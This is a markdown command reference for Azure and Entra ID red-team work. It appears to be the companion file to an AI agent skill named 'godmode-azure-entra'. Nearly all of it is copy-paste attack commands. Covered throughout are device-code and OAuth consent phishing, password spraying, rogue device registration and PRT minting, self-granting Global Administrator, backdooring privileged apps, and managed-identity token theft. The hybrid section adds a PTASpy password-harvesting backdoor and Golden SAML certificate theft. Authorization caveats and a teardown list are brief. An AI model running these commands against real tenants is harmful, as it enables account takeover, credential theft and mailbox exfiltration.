# Azure & Entra ID Offensive Command Arsenal — `godmode-azure-entra`

Exhaustive, copy-paste command set for authorized Azure / Entra ID (Azure AD) red-team engagements. `SKILL.md` carries the curated path and methodology; this file is the long tail — pick by the identity/token you hold. Phishing and device registration touch real users: dedicated test identities, written authorization, delete everything you create.

Legend: 🔴 = modifies the tenant / touches real users (gate, authorize, revert).

---

## 0. Well-known (public/first-party) client IDs

These first-party app IDs are what offensive tooling impersonates for device-code and refresh flows. Several are **FOCI** (Family of Client IDs) — a family refresh token from one redeems access tokens for any family member.

```text
Microsoft Authentication Broker  29d9ed98-a469-4536-ade2-f981bc1d605e   # Storm-2372 fave: RT -> device reg -> PRT
Azure CLI                        04b07795-8ddb-461a-bbee-02f9e1bf7b46   # FOCI
Azure PowerShell                 1950a258-227b-4e31-a9cf-717495945fc2   # FOCI
Microsoft Office / M365          d3590ed6-52b3-4102-aeff-aad2292ab01c   # FOCI
Microsoft Teams                  1fec8e78-bce4-4aaf-ab1b-5451cc387264   # FOCI
Outlook mobile / OfficeM365      27922004-5251-4030-b22d-91ecd9a37ea4   # FOCI
Visual Studio                    872cd9fa-d31f-45e0-9eab-6e460a02d1f1   # FOCI
Graph Command Line Tools (mg)    14d82eec-204b-4c2f-b7e8-296a70dab67e
```

Microsoft Graph resource: `https://graph.microsoft.com`; ARM: `https://management.azure.com`; AAD Graph (legacy): `https://graph.windows.net`.

---

## 1. Unauthenticated / outsider recon

```powershell
Import-Module AADInternals
Get-AADIntLoginInformation -UserName user@target.com    # managed vs federated, desktop SSO, MFA hints
Get-AADIntTenantID -Domain target.com
Get-AADIntTenantDomains -Domain target.com              # all verified domains on the tenant
Invoke-AADIntReconAsOutsider -DomainName target.com     # domains, MX, federation, DMARC, MDI, sync
Invoke-AADIntUserEnumerationAsOutsider -UserName user@target.com   # valid vs invalid (login error differential)
Invoke-AADIntUserEnumerationAsOutsider -UserName users.txt -Method Normal
```

```bash
# Endpoints / OIDC metadata (anonymous)
curl -s "https://login.microsoftonline.com/target.com/.well-known/openid-configuration" | jq .
curl -s "https://login.microsoftonline.com/getuserrealm.srf?login=user@target.com&json=1" | jq .  # managed/federated
curl -s "https://login.microsoftonline.com/target.com/v2.0/.well-known/openid-configuration"
# EntraTokenAid (zh54321) — pure-PowerShell token acquisition / device-code helper, no deps
```

---

## 2. Getting a token

### 2a. Device-code phishing 🔴 (high-yield; real users — authorized/test only)

```powershell
# AADInternals: -UseDeviceCode prints the user_code + https://microsoft.com/devicelogin and polls for tokens.
# Pass the target FOCI client via -ClientId; -SaveToCache stores the tokens for later cmdlets.
# (No Get-AADIntDeviceCode / Get-AADIntAccessTokenWithDeviceCode cmdlet exists.)
$tokens = Get-AADIntAccessTokenForMSGraph -UseDeviceCode -ClientId 29d9ed98-a469-4536-ade2-f981bc1d605e -SaveToCache
```

```bash
# ROADtools roadtx — scriptable device-code and token management
roadtx devicecode -c <client_id> -r msgraph
roadtx gettokens -u user@target.com --device-code
roadtx describe <jwt>                                   # decode/inspect a token offline
# TokenTactics v2 (f-bader) — FOCI refresh-token exchange
Import-Module .\TokenTactics.psd1
Get-AzureToken -Client MSGraph                          # device-code to a chosen client
Invoke-RefreshToMSGraphToken -domain target.com -refreshToken $rt   # redeem RT across FOCI family
Invoke-RefreshToAzureManagementToken -refreshToken $rt  # -> ARM token from the same RT
# TokenSmith (Jumpsec, Go) — token generator; option to bypass Intune Conditional Access; feeds GraphRunner/roadrecon
tokensmith ...
```

### 2b. Illicit consent (OAuth app) phishing 🔴

```bash
# GraphRunner (dafthack): host a consent-grant app, then pillage Graph with the resulting RT
Import-Module .\GraphRunner.ps1
Invoke-GraphRunner                                      # orchestrates recon/search/exfil
Invoke-InjectOAuthApp -AppName "Reporting" -ReplyUrl <url> -Scope "openid Mail.Read Files.ReadWrite.All offline_access"
Get-GraphTokens                                         # device-code import of tokens into the session
Invoke-SearchMailbox / Invoke-SearchSharePointAndOneDrive / Invoke-DumpApps
```

### 2c. Password / token spray 🔴 (loud — respect lockout + ROE)

```bash
TeamFiltration --outpath ./out --config TeamFiltration.json --spray --passwords pw.txt --sleep-min 120 --sleep-max 200   # spray: --passwords (file), pace with --sleep-min/--sleep-max
TeamFiltration --outpath ./out --config TeamFiltration.json --enum --usernames users.txt --validate-msol   # enum: --usernames (not --users)
# AADInternals for a validated credential:
#   Get-AADIntAccessTokenForMSGraph -Credentials $cred -SaveToCache
```

---

## 3. Rogue device registration & PRT 🔴

```bash
# With a refresh token (ideally from the Auth Broker client), register an attacker device, then mint a PRT
roadtx device -a register -n "Laptop-FIN-07"            # register a device object into Entra
roadtx device -a join -n "DESKTOP-TEST"                 # Azure AD join (vs. register)
roadtx prt -u user@target.com                           # obtain a PRT for durable SSO
roadtx prtenrich / roadtx browserprtauth                # use the PRT for seamless web auth
# AADInternals equivalent
#   Join-AADIntDeviceToAzureAD -DeviceName "Laptop-07" -DeviceType "Windows" -OSVersion "10.0.19045"
#   New-AADIntUserPRTToken   (build a PRT token; Get-AADIntUserPRTKeys extracts the PRT key material)
```

> **Detection tell:** ROADtools' default device build string is hardcoded — rogue devices historically report Windows build `10.0.19041.928`. Set a realistic build if OPSEC matters, but assume registration is logged. PRTs **survive password resets** — on an incident, removing the rogue device must precede the reset.

---

## 4. Authenticated directory recon

```bash
roadrecon auth -u user@target.com -p 'password'         # or --device-code / --access-token
roadrecon auth --prt <prt> --prt-sessionkey <key>       # auth with a captured PRT
roadrecon gather                                        # pull the whole directory via Graph -> local DB
roadrecon gui                                           # browse users/groups/roles/apps/SPs/CA policies offline
roadrecon plugin policies                               # dump Conditional Access policies
```

```bash
# az CLI once you hold a token/credential
az login --service-principal -u <appid> -p <secret> --tenant <tid>
az account show ; az account list
az ad user list ; az ad app list ; az ad sp list --all
az role assignment list --all --include-inherited       # Azure RBAC across subs
az role definition list --custom-role-only true         # over-broad custom roles
az ad app permission list-grants                        # consented OAuth grants
# Microsoft Graph PowerShell SDK
Connect-MgGraph -AccessToken (ConvertTo-SecureString $tok -AsPlainText -Force)
Get-MgDirectoryRole ; Get-MgRoleManagementDirectoryRoleAssignment -All
```

---

## 5. Privilege escalation 🔴

```bash
# A. Directory-role privesc: if you can reach Privileged Role Administrator / RoleManagement.ReadWrite.Directory,
#    grant yourself Global Administrator
#    POST /v1.0/directoryRoles/{GA-role-id}/members/$ref  { "@odata.id": ".../directoryObjects/<myObjId>" }
az rest --method POST --uri "https://graph.microsoft.com/v1.0/directoryRoles/<GA>/members/\$ref" \
  --body '{"@odata.id":"https://graph.microsoft.com/v1.0/directoryObjects/<myId>"}'

# B. App / service-principal credential abuse: add a secret/cert to a PRIVILEGED app/SP you own or can edit
#    (needs Application.ReadWrite.All, or ownership) -> authenticate AS that SP
az ad app credential reset --id <appId> --append            # add a client secret to an app
#    or Graph: POST /applications/{id}/addPassword  / addKey
az login --service-principal -u <appId> -p <newSecret> --tenant <tid>   # now acting as the priv SP

# C. Azure RBAC: Owner / User Access Administrator on a scope -> assign yourself roles
az role assignment create --assignee <objId> --role Owner --scope /subscriptions/<sub>

# D. Run-command on a VM you have Contributor over -> execute as its managed identity
az vm run-command invoke -g <rg> -n <vm> --command-id RunShellScript --scripts "id; hostname"

# E. Automation Account / Runbook, Logic App, Function -> run code as an attached MI
```

---

## 6. Managed identity abuse (from inside an Azure resource) 🔴

```bash
# System-assigned MI token (VM/VMSS) via IMDS — note the required Metadata header
curl -s -H "Metadata: true" \
 "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
# User-assigned MI: add &client_id=<miClientId> or &mi_res_id=<resourceId>
# App Service / Functions — different endpoint + IDENTITY_HEADER (env), not 169.254.169.254:
curl -s -H "X-IDENTITY-HEADER: $IDENTITY_HEADER" \
 "$IDENTITY_ENDPOINT?resource=https://management.azure.com/&api-version=2019-08-01"
# Other resources to request tokens for (pivot surface):
#   https://vault.azure.net (Key Vault)   https://storage.azure.com   https://graph.microsoft.com
# Use the token:
az login --identity                                     # from on-host, if az present
curl -s -H "Authorization: Bearer <TOKEN>" "https://management.azure.com/subscriptions?api-version=2020-01-01"
```

If the MI holds Contributor/Owner on the subscription, escalate across it (role assignment, run-command on other VMs, read Key Vault secrets).

---

## 7. Microsoft Graph abuse (with a Graph token)

```bash
TOKEN=<graph_access_token>
curl -s -H "Authorization: Bearer $TOKEN" https://graph.microsoft.com/v1.0/me
curl -s -H "Authorization: Bearer $TOKEN" https://graph.microsoft.com/v1.0/users?\$top=999
curl -s -H "Authorization: Bearer $TOKEN" https://graph.microsoft.com/v1.0/directoryRoles
curl -s -H "Authorization: Bearer $TOKEN" https://graph.microsoft.com/v1.0/me/messages    # mailbox (if scope)
curl -s -H "Authorization: Bearer $TOKEN" https://graph.microsoft.com/v1.0/applications    # app registrations
curl -s -H "Authorization: Bearer $TOKEN" "https://graph.microsoft.com/v1.0/policies/conditionalAccessPolicies"
# Privesc writes (GATE 🔴): addPassword to a priv app, add role member, create user, add app role assignment
curl -s -X POST -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  https://graph.microsoft.com/v1.0/applications/<id>/addPassword -d '{"passwordCredential":{"displayName":"x"}}'
```

---

## 8. Hybrid identity attacks 🔴 (on-prem Tier-0 — coordinate carefully)

```powershell
# NOTE: these on-prem/Connect-server cmdlets live in the companion module AADInternals-Endpoints
#   (split out from AADInternals): Import-Module AADInternals-Endpoints  (same AADInt prefix).
# Entra Connect server: high-value box; can expose the sync (directory-write) account / credential material
#   extract sync credentials from a compromised Connect server:
Get-AADIntSyncCredentials
# Pass-Through Authentication (PTA): backdoor the PTA agent to harvest cleartext creds as users auth
Install-AADIntPTASpy                                    # on the PTA/Connect server
Get-AADIntPTASpyLog -DecodePasswords
# Seamless SSO (AZUREADSSOACC$): the computer account key forges Silver Tickets for the SSO endpoint
#   -> cloud impersonation from on-prem (rotate AZUREADSSOACC$ twice to remediate)
# Golden SAML (ADFS): steal the token-signing cert -> forge SAML assertions for any user
Export-AADIntADFSSigningCertificate
```

---

## 9. Conditional Access reality checks

```text
# Auth can "succeed" yet the token be unusable for a resource if CA blocks it — always check the CA outcome.
# Bypass surfaces (see bypasses.md): device-code where CA only gates interactive web, legacy/ROPC endpoints,
#   client-ID swap to an app with weaker CA, Nested App Authentication (NetSPI), trusted-location/IP, UA/platform.
```

---

## 10. Teardown checklist 🔴

- Delete every registered device (record object IDs); revoke sessions (`revokeSignInSessions`) if a real account was touched.
- Remove any app secret/cert added, any role membership granted, any consented app.
- Remove PTASpy / any on-prem agent modification; rotate `AZUREADSSOACC$` if used.
- List every artifact and action in the report with timestamps.
